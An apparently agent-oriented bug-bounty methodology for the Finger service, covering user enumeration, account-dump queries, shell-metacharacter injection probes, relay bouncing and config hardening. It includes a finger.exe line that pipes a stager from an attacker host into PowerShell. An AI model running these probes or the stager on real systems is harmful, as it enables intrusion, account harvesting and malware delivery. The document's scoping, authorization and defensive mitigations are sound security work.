---
technology: "Finger"
kind: bug-bounty-methodology
audience: ai-agent
family: network-services
version: "1.1"
source: "corpus-grounded finger methodology, enriched to the FastAPI-standard structure 2026-12-03"
provenance: "corpus-grounded (1 writeup: Solaris fingerd + pentestmonkey finger-user-enum with seclists names — the corpus's only finger attack chain) + upstream-verified (RFC 1288 query grammar; classic fingerd CVEs 1999-0152 / 1999-0197 / 2001-1503; 0xffsec service handbook query forms consulted and rewritten). Thin unit, upstream-heavy by design. Companion overview: [[finger|Finger]]. Phase 5 additions: rewritten from HackTricks (hacktricks/src/network-services-pentesting/pentesting-finger.md), CC BY-NC 4.0, accessed 2026-11-13 — finger.nse verified in the nmap repo (categories default/discovery/safe), finger-user-enum -T/-r flags verified against the script source, finger.exe LOLBAS entry verified on lolbas-project.github.io, metasploit finger_users module verified in the metasploit repo; HT's 'fat-finger.nse' not carried (absent from nmap and no verifiable upstream found). Enrichment pass 2026-12-03 (to FastAPI standard): RFC 1288 forwarding/grammar re-read at rfc-editor.org (Q2 forwarding MUST-provide-or-refuse; recursive {H} so no cap on @host tokens); finger-user-enum -r relay semantics re-verified against pentestmonkey's own tool page; nmap finger.nse category list re-verified; finger.exe ClickFix abuse grounded in SANS ISC diary 32492 (Didier Stevens, 2025-11-16: finger.exe not proxy-aware, fixed TCP/79, retrieves script over finger) and Dark Reading / Huntress reporting (Lumma/IronPython/NetSupport payloads; outbound TCP/79 monitoring + Run-dialog restriction as mitigations). Added: config VULNERABLE/SECURE pairs, noise/scope discipline, CVE quick table, coverage closeout. No prior field altered."
---

# Finger bug bounty methodology

Target model: fingerd on 79/tcp, pre-auth query/response, no encryption, no rate limits.
The daemon family (Solaris in.fingerd, BSD-lineage in.fingerd, cfingerd) decides which
advanced probes apply; the enumeration core applies to all. Authorization assumed; all
steps are read-only probes by nature.

The single most productive sentence for this protocol: **a reply is the vulnerability.**
Finger discloses accounts by design, so the work is not "find the bug" — it is *calibrate
the oracle, harvest the list, and measure what the list unlocks* — plus one cheap shot each
at the historic dumps, the metacharacter class, and the forwarding relay. Every technique
below is single-request or low-volume and read-only; the one state-changing frontier
(metacharacter RCE, the finger.exe LOLBIN) is gated explicitly where it appears.

## Triage table

| Surface | Gate | Pre-auth? | Payoff |
|---|---|---|---|
| User enumeration | any fingerd | yes | Valid account list for brute/phishing — Info/Low |
| Logged-in/active users (`finger @host`) | most fingerds | yes | Session presence, idle times — Info |
| All-accounts dump (`0@`, padded-string form) | old Solaris/Unix stacks (CVE-1999-0197 / CVE-2001-1503) | yes | Full account inventory — Low/Medium |
| Command execution via metacharacters | historic program-passthrough fingerds (CVE-1999-0152) | yes | RCE — Critical |
| Finger bouncing (`@a@b` forwarding) | forwarding-enabled fingerds (Solaris) | yes | Internal relay/pivot — Medium |

### Where the money is (triage priority)

| Priority | Class | Where it applies | Typical severity |
|---|---|---|---|
| 1 | Metacharacter command execution | historic program-passthrough fingerds only | Critical (pre-auth RCE) |
| 2 | All-accounts dump (`0@`, padded-string) | old Solaris/Unix stacks | Low–Medium |
| 3 | Finger bouncing / relay | forwarding-enabled daemons | Medium (crosses trust zones) |
| 4 | User enumeration | every fingerd | Low — its weight is what it unlocks |
| 5 | Logged-in/idle/mail disclosure | most fingerds | Info — phishing/targeting pre-work |

The order is severity-by-likelihood-of-payout, not order-of-operations. **Work the phases
below in sequence** (0 → fingerprint, 1 → enumerate, 2–4 → the historic classes): the
enumeration you do in Phase 1 is Low on its own but is the input that makes everything else —
and every brute-force elsewhere on the target — cheaper.

## Phase 0 — Confirm and fingerprint

**Precondition:** 79/tcp reachable. Finger answers before any authentication, so a single
raw query both confirms the service and calibrates the oracle.

```bash
nmap -p 79 -sV 198.51.100.10
# 79/tcp open  finger  (banner line often names the stack: "Sun Solaris fingerd")
# raw handshake — finger answers before any auth:
echo "root" | nc -n 198.51.100.10 79
#   → login, Real Name, directory, shell, last-login, mail status  = oracle confirmed
finger root@198.51.100.10     # same via client; -l for the long multi-line form
```

Calibrate the oracle before anything else: query a name certain to exist (`root`), a
random string, and an empty query (`finger @198.51.100.10` — lists logged-in users).
Record the reply-shape difference; that asymmetry is your enumeration signal.

**Expected three-way calibration:**

| Query | Expected on a live username oracle |
|---|---|
| `root` (known-present) | full record: login, real name, home, shell, last login, mail |
| `zzqx-no-such-user` (random) | error / empty / "no such user" — a *different* shape |
| `@host` (empty) | current logged-in users, or empty when nobody is on |

**Decision point:** if `root` and the random string return the *same* shape (both empty,
both identical boilerplate), the daemon is not a usable oracle on this stack — note it and
move to Phases 2–4, which do not depend on reply asymmetry. If they differ, the asymmetry
*is* your enumeration primitive; proceed to Phase 1.

**Evidence to capture:** the three raw replies verbatim (the `root`-vs-random diff is the
proof the oracle exists), the banner line from `nmap -sV`, and the daemon family you infer
from it (Solaris / BSD / cfingerd) — that family gates which later phases apply.

## Phase 1 — User enumeration (the primary play)

Observed chain: against Solaris fingerd, run pentestmonkey's finger-user-enum
with a seclists username list; it walks names and reports which return records — the
chain recovered the target's real interactive users this way, then aimed SSH at them.

**Precondition:** a confirmed reply asymmetry from Phase 0. Without it, enumeration returns
noise, not signal.

```bash
# pentestmonkey finger-user-enum (perl) + a name list
./finger-user-enum.pl -U /usr/share/seclists/Usernames/Names/names.txt -t 198.51.100.10
# equivalent DIY loop (same signal, no tool):
while read u; do echo "== $u"; finger "$u@198.51.100.10"; done < names.txt
```

Expected output per hit: login, full name, home dir, shell, last login, unread-mail
count, `.plan`/`.project` text. Everything beyond the username is bonus recon — real
names feed password guesses (FirstLast, flast), `.plan` files leak project and host
names. Severity of the enumeration itself: Low; report it as feeding material for the
phishing/brute findings that follow.

**Noise and scope discipline — read before you launch a list.** fingerd on legacy hardware
is slow and almost never rate-limited, which tempts a full wordlist at full speed; resist it.

- Start with a **small, high-signal list** (`root`, common service accounts, the real names
  you already have) and confirm the oracle behaves before unleashing `names.txt`. Keep
  finger-user-enum's resolver fan-out at its **default of 5 processes** (`-m`); raising it
  turns a quiet probe into a de-facto flood against a 1991-era box that may fall over.
- Enumeration is itself a Low finding — you do **not** need the whole SecLists corpus to
  prove it. One list pass that recovers a handful of real interactive users is sufficient
  evidence; a 100k-name hammering run is noise that risks the target and buys nothing.
- Do **not** pivot the recovered names into an SSH/VPN spray within this phase. The spray is
  a separate, higher-risk action against a *different* service and belongs under its own
  authorization and rate limits — finger's job is to hand you the list, not to use it.

**Evidence to capture:** the recovered account list (logins + real names), a sample full
record showing the disclosed fields, and the calibration diff from Phase 0 that proves the
list is real and not boilerplate. Report the list as impact; report the per-record
`.plan`/mail/idle leakage as the targeting amplifier.

## Phase 2 — Special queries (historic dumps)

One cheap, non-destructive shot each on old Unix stacks — RFC-1288-era daemons
interpret these specially (classic CVEs 1999-0197, 2001-1503):

```bash
finger 0@198.51.100.10                       # some fingerds: account dump
finger "'a b c d e f g h'@198.51.100.10"      # padded-string form: all-accounts listing
finger -l user@198.51.100.10                  # long form: maximum detail per record
```

Also try dictionary words as queries (admin, guest, operator, project): some daemons
match partial strings and return every account containing them.

**Decision point:** a reply that returns *many* records to a single query (not just the one
you named) is the dump behaving — capture it and treat the account inventory as the finding
(Low–Medium, because it is a wholesale disclosure, not a one-at-a-time walk). A reply that
returns only the literal string you typed, or an error, means this stack does not implement
the special form; record not-vulnerable and move on. Each form is **one shot** — these are
calibration probes, not a loop; there is nothing to brute here.

**Evidence to capture:** the query sent and the full multi-record reply, side by side with a
single-name query from Phase 1 so the "one query, whole directory" asymmetry is visible.

## Phase 3 — Metacharacter / command-injection probes

Historic BSD-lineage fingerds passed the query toward a program, so shell
metacharacters could execute (CVE-1999-0152 class). Modern stacks treat the query as
data; the probe is cheap either way:

```bash
finger "|/bin/id@198.51.100.10"
finger "root;/usr/bin/id@198.51.100.10"
finger "'`id`'@198.51.100.10"
```

Any reply that contains command *output* (uid/gid lines) instead of a user record or an
error is RCE — capture the transcript verbatim and stop; escalate through the program
chain only under explicit authorization. No output means the daemon sanitized or never
executed; record as not-vulnerable on this stack.

**Decision point (and the hard stop):** `id` is the whole proof. A single `uid=…gid=…` line
in the reply is unambiguous pre-auth RCE — **do not** chain a second command, read files,
write a shell, or pivot. The uid line is a complete, defensible finding; anything past it is
post-exploitation that needs its own written authorization and almost always exceeds a
bounty's rules of engagement. If no command output appears, the query was handled as data:
mark the stack not-vulnerable to this class and move on.

**Evidence to capture:** the exact query string and the verbatim reply containing the `id`
output, with a timestamp. Nothing else — resist the urge to demonstrate "impact" by running
more; the triager needs the uid line, not a filesystem tour.

## Phase 4 — Finger bouncing (relay)

Forwarding fingerds (Solaris lineage) accept chained destinations, relaying the query
to an inner host as if originating from the fingerd itself:

```bash
finger @198.51.100.20@198.51.100.10     # ask 10 to query 20's logged-in users
finger root@198.51.100.20@198.51.100.10 # relayed user lookup
```

Value: enumerating hosts you cannot reach directly and sourcing queries from a trusted
internal origin. Map reachable inner fingerds this way; the relay is a Medium finding
on its own when it crosses trust zones.

RFC 1288 is explicit about this surface: the forwarding query form (`{Q2}`) is "a request
to forward a query to another RUIP", the host token `{H}` is **recursive** so the grammar
places no cap on the number of chained `@host` tokens, and a conformant daemon **MUST either
provide the forwarding service or actively refuse it** — silent forwarding is the
vulnerable middle ground the RFC warns implementors against. That gives you a crisp
decision point.

**Decision point:** send the single-hop relay (`finger @INNER@OUTER`) and read the origin of
the reply. A record for the *inner* host returned through the *outer* one = forwarding is on
and crosses a trust boundary → Medium, because you are now sourcing queries from a trusted
internal origin and reaching hosts you cannot address directly. An explicit refusal =
RFC-conformant, not a finding. No/empty reply = inconclusive; try one `root@INNER@OUTER`
before concluding. Keep chains **short** — one or two hops to demonstrate the relay; a long
recursive chain is noise and a potential loop against fragile daemons.

**Evidence to capture:** the relayed query, the inner-host reply, and a control query proving
you cannot reach the inner host directly from your position — that control is what turns
"finger answered" into "finger bridged a trust zone."

## Phase 5 — Tooling and probe-form additions (upstream additions, 2026-11-13)

**nmap's finger NSE** (default/discovery/safe) automates the null query — it retrieves
the current user list in a `nmap -sV -sC -p 79` sweep with no extra flags.

**Batch and differential probe forms** when the daemon is not stock Solaris/BSD — the
raw-socket equivalents of what metasploit's `auxiliary/scanner/finger/finger_users`
tries automatically (empty, `0`, and `.` queries; multi-name requests when the daemon
accepts them; single-user fallback when not; results stored as a `finger.users` note
ready to feed SSH/VPN/spray workflows):

```
printf 'root admin oracle mysql ftp user test\r\n' | nc -n 198.51.100.10 79
printf 'root,admin,oracle,mysql\r\n' | nc -n 198.51.100.10 79   # comma form, older daemons
printf '\r\n' | nc -n 198.51.100.10 79                           # null query = logged-in users
```

**finger-user-enum flags beyond `-U`/`-t`** (verified against the script itself):
`-T <file>` walks a target list, and `-r <relay-host>` routes every query through an
intermediate fingerd — the scripted form of Phase 4's manual relay, enumerate an
unreachable inner host's accounts through a reachable outer one. The relay invocation is
`./finger-user-enum.pl -U users.txt -t INNER -r OUTER`: your host sends no packets to
`INNER` — the queries originate from `OUTER`. `-m` sets the resolver-process fan-out
(default 5 — keep it there, per Phase 1's noise discipline) and `-p` the port (default 79).

**Windows finger.exe as a delivery/ingress LOLBIN**: finger.exe is a signed Windows
binary that fetches arbitrary text from any finger server on TCP/79 and prints it —
so on a Windows box it doubles as attacker-controlled-channel transport (LOLBAS
documents it): `cmd /c finger a@ATTACKER_IP > payload.txt` stages text to disk, and
`finger a@ATTACKER_IP | powershell -nop -` pipes a plaintext stager straight into a
shell. This is not theoretical history — in **November 2025** public reporting documented
active ClickFix campaigns using exactly this primitive: a fake CAPTCHA / "verification"
lure gets the victim to paste a `finger <nonce>@<attacker-domain>` command into the Run
dialog, finger.exe retrieves the attacker's script over TCP/79, and the output is piped
into `cmd`/PowerShell (observed payloads in that wave included Lumma stealer, an IronPython
loader, and a hidden NetSupport RAT). Two operational facts make it blockable and worth a
specific defensive note in your report:

- **finger.exe is not proxy-aware and the port is fixed at TCP/79.** An environment with an
  *explicit* egress proxy (all traffic forced through it) blocks finger.exe outright; a
  *transparent* proxy still lets it through if TCP/79 is allowed. So the live mitigations
  are: alert on outbound TCP/79, alert on `finger.exe` spawning with a network argument
  (especially child of a browser or `explorer.exe` via the Run dialog), and restrict the Run
  dialog where policy allows. Relevant when your engagement includes endpoint tradecraft,
  not just service enumeration.

**Shodan**: `port:79 USER` surfaces finger-exposed hosts.

## Config pairs — the daemon's exposure is a configuration choice

Finger has no application code to audit on the target; the "code-level" failure modes live
in the daemon's service configuration and the forwarding switch. The useful VULNERABLE/SECURE
pairs are therefore config pairs — these are what your remediation section points at.

**Service exposure (inetd/xinetd/systemd).** The disclosure exists only because something
is listening on 79.

```ini
# VULNERABLE — fingerd enabled and world-reachable (classic /etc/inetd.conf)
finger  stream  tcp  nowait  nobody  /usr/sbin/in.fingerd  in.fingerd

# SECURE — the line is removed (or disabled) and the port answers to nobody
#   inetd:   delete the finger line and HUP inetd
#   xinetd:  disable = yes   in /etc/xinetd.d/finger
#   systemd: systemctl disable --now finger.socket
# There is no hardened fingerd worth defending on a 1991 protocol — remove the service.
```

**Forwarding (the Phase 4 primitive).** On stacks that keep fingerd, forwarding is the
setting that turns a local oracle into an internal relay.

```conf
# VULNERABLE — cfingerd / in.fingerd variants that silently forward {Q2} chained queries
#   (RFC 1288: a daemon MUST provide OR actively refuse forwarding — silent relay is the trap)
allow_forwarding = yes        # cfingerd-style: relays finger @inner@this to inner

# SECURE — refuse forwarding explicitly; answer only for the local host
allow_forwarding = no
```

Test the VULNERABLE shape with the Phase 4 relay query; the SECURE shape returns an explicit
refusal to `finger @INNER@OUTER`. The security verdict is binary and matches the RFC: provide,
or *refuse* — never forward silently.

## Reporting notes

Enumeration is usually Info/Low — its weight is what it unlocks; quote the reply-shape
calibration (root vs random) as evidence and the recovered account list as impact. A
metacharacter hit is Critical pre-auth RCE; include the exact query and output. The
bouncing relay is Medium with the inner-host evidence. Remediation framing: disable
fingerd; there is no hardened configuration worth defending on a 1991 protocol.

Structure every finding impact-first: title (what the reply hands an attacker), precondition
(79/tcp reachable, read-only), PoC (one query, expected-vs-actual reply), evidence (the
verbatim reply and the Phase 0 calibration diff), remediation (the config pair above). Never
exfiltrate beyond the proof — one uid line, one account list sample, one relayed record.

## Coverage closeout — falsifiable claims

Frame coverage as claims you tried to *disprove* and could not. For each, record the probe,
the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The daemon is a usable username oracle | `root` and a random name return the *same* reply shape (Phase 0 calibration flat) |
| A single query dumps the whole account directory | `0@`, padded-string, and dictionary-word queries each return only the literal query or an error (Phase 2) |
| The query line reaches a shell/program (RCE) | metacharacter queries (`|id`, `;id`, `` `id` ``) return a user record or error, never `uid=…` output (Phase 3) |
| The daemon relays queries across a trust boundary | `@inner@outer` chaining is explicitly refused or returns nothing, and the RFC-mandated refuse-or-provide holds (Phase 4) |
| Logged-in/idle/mail state leaks live user activity | `@host` and `-l` replies carry no session, idle, or mail-status fields |

The claim you cannot close from the network: whether the recovered account list is *useful*
against other services — that is a property of SSH/VPN/mail hardening, not of finger. Name it
as the amplifier it is, under its own authorization, not as a finger finding.

## Appendix — Tool map

- **nmap** (`-p 79 -sV`) — service confirmation — Phase 0.
- **finger / nc** — query client and raw socket forms — Phases 0-4.
- **finger-user-enum (pentestmonkey)** — list-walking enumeration — Phase 1.
- **seclists** (username wordlists) — Phase 1 input.
- Tools vault companions by name: nmap, netcat, seclists.

## CVE quick table (verified)

Finger's exploitable daemon CVEs are all ancient — this is a legacy protocol with no current
daemon-side advisory activity. Treat the three classics as *per-target* hypotheses to verify
on old estates, never as claims by banner. The only *current-year* live technique is
client-side: the finger.exe LOLBIN abused in the November 2025 ClickFix wave.

| ID / item | Class | Where it lives | Note |
|---|---|---|---|
| CVE-1999-0152 | Program-passthrough command execution | historic BSD-lineage in.fingerd | Phase 3 metacharacter RCE; ancient, verify per target |
| CVE-1999-0197 | `0`/null-query account dump | old Solaris/Unix stacks | Phase 2; one shot, non-destructive |
| CVE-2001-1503 | Padded-string all-accounts listing | Solaris-era fingerd | Phase 2; the `'a b c d…'@host` form |
| finger.exe ClickFix (2025-11) | Signed-LOLBIN malware delivery over TCP/79 | Windows endpoints | Phase 5; not a daemon CVE — client-side tradecraft; mitigations: block outbound 79, restrict Run dialog |

All three CVEs are still present on unmodified Solaris-era estates; verify per target rather
than claiming by banner alone.

## References

- RFC 1288, The Finger User Information Protocol (query grammar, forwarding {Q2} MUST-provide-or-refuse, Security Considerations) — https://www.rfc-editor.org/rfc/rfc1288
- nmap finger NSE (categories default/discovery/safe) — https://nmap.org/nsedoc/scripts/finger.html
- finger.nse source — https://sources.debian.org/src/nmap/7.93+dfsg1-1/scripts/finger.nse
- pentestmonkey finger-user-enum (flags -U/-u, -T/-t, -r relay, -m, -p) — https://pentestmonkey.net/tools/finger-user-enum
- metasploit auxiliary/scanner/finger/finger_users — https://www.rapid7.com/db/modules/auxiliary/scanner/finger/finger_users
- LOLBAS finger.exe entry — https://lolbas-project.github.io/lolbas/Binaries/Finger/
- SANS ISC diary 32492, "Finger.exe & ClickFix" (Didier Stevens, 2025-11-16; finger.exe not proxy-aware, fixed TCP/79, retrieves script over finger) — https://isc.sans.edu/diary/Fingerexe+ClickFix/32492/
- Dark Reading, "Decades-Old Windows Utility Powers Modern ClickFix Attack" (Lumma/IronPython/NetSupport payloads; outbound TCP/79 + Run-dialog mitigations, per Huntress) — https://www.darkreading.com/cyberattacks-data-breaches/decades-old-windows-utility-modern-clickfix-attack
- HackTricks, 79 - Pentesting Finger (probe forms consulted and rewritten) — https://book.hacktricks.xyz/network-services-pentesting/pentesting-finger
